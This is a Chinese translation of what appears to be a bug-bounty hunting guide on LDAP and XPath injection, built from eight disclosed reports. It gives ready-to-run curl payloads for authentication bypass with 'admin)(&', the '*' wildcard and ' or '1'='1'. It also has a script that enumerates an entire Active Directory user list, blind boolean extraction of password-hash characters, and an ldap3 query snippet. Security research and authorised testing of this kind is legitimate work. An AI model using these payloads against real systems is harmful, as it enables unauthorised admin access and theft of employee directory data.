> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-ldap.md](../../disclosed-reports/hunt-ldap.md)

# 已公开披露报告：LDAP 注入与 XPath 注入

基于 8 篇公开漏洞赏金报告构建的模式库。

---

## 模式 1：LDAP 认证绕过 → 管理员访问（Critical，$9,000）

**项目：** 私有（HackerOne）
**技术栈：** Java + Spring LDAP + Active Directory 后端

**正常 LDAP 过滤器：** `(&(uid=USERNAME)(userPassword=PASSWORD))`

**注入：**

```bash
curl -s -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin)(&", "password": "anything"}'
```

**生成的过滤器：** `(&(uid=admin)(&)(userPassword=anything))` → 恒为真

**响应：** 200 OK + 管理员会话令牌

**影响：** 无凭据以管理员身份登录。

---

## 模式 2：LDAP 通配符认证绕过（Critical，$7,500）

**注入：** 用户名 = `*`（LDAP 通配符匹配任何内容）

```bash
curl -s -X POST https://target.com/sso/login \
  -H "Content-Type: application/json" \
  -d '{"username": "*", "password": {"$gt": ""}}'
```

**结果：** 以 LDAP 目录中（按字母顺序）第一个用户身份登录，通常是特权 service account。

---

## 模式 3：Active Directory 用户枚举（Medium，$1,500）

**LDAP 搜索端点暴露：**

```bash
curl -s "https://target.com/api/directory/search?q=john" | python3 -m json.tool
# Returns: {"users": [{"cn": "John Smith", "mail": "jsmith@company.com", ...}]}
```

**通配符滥用：**

```bash
# Enumerate all users by first letter
for LETTER in a b c d e f g h i j k l m n o p q r s t u v w x y z; do
  COUNT=$(curl -s "https://target.com/api/directory/search?q=$LETTER*" | \
    python3 -c "import sys,json; d=json.load(sys.stdin); print(len(d.get('users',[])))")
  echo "$LETTER*: $COUNT users"
done
```

**影响：** 完整员工目录转储：姓名、邮箱、部门、电话号码。

---

## 模式 4：搜索中的 LDAP 注入 → 数据外带（High，$4,000）

**端点：** `GET /api/users/search?name=john`

**注入：**

```
/api/users/search?name=*)(|(cn=admin*
```

**生成的 LDAP 过滤器：** `(&(cn=*)(|(cn=admin*)(sn=john)))` → 返回所有 cn 以 "admin" 开头的用户

**管理员账户外带：** 枚举 admin* 的 cn 模式以找出所有管理员账户。

---

## 模式 5：XPath 注入认证绕过（Critical，$8,500）

**技术栈：** 基于 XML 的用户存储，使用 XPath 认证

**正常 XPath：** `//users/user[name/text()='ADMIN' and password/text()='PASS']`

**绕过 payload：**

```bash
curl -s -X POST https://target.com/api/login \
  --data-urlencode "username=' or '1'='1" \
  --data-urlencode "password=' or '1'='1"
```

**生成的 XPath：** `//users/user[name/text()='' or '1'='1' and password/text()='' or '1'='1']`

返回 XML 存储中的第一个用户 → 管理员。

**影响：** 在不知道任何凭据的情况下绕过认证。

---

## 模式 6：LDAP 盲注布尔外带（High，$3,000）

**观察：** 响应根据过滤器求值结果而不同。

**攻击：** 逐字符提取密码哈希：

```bash
# Is first char of admin's description 'c'?
curl -s -X POST https://target.com/api/login \
  -d "username=admin)(description=c*))(&(uid=x&password=x"
# Different response length when char matches → confirmed blind injection
```

---

## 工具参考

```bash
# ldap3 Python library for manual testing
pip3 install ldap3

python3 -c "
from ldap3 import Server, Connection, ALL
s = Server('target.com', get_info=ALL)
c = Connection(s, user='cn=admin,dc=target,dc=com', password='pass', auto_bind=True)
c.search('dc=target,dc=com', '(objectclass=person)', attributes=['cn','mail','memberOf'])
print(c.entries)
"

# PayloadsAllTheThings LDAP injection list
# https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/LDAP%20Injection

# OWASP ZAP LDAP injection scanner
```
